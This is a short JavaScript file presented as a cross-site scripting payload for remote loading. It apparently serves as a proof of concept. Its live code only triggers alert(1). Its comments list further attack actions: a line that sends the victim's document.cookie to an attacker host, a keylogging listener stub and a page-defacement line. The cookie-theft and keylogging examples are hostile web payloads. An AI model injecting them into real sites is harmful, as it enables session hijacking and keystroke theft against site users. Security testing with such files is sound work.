// xss.js - Malicious JavaScript for remote loading
alert(1);
//alert('XSS executed from remote file!');

// Additional malicious actions could be included here
// For example:
// - Stealing cookies: document.location='http://attacker.com/steal.php?cookie='+document.cookie;
// - Keylogging: document.addEventListener('keypress', function(e) { /* send keys to attacker */ });
// - Defacing the page: document.body.innerHTML = '<h1>Hacked</h1>';
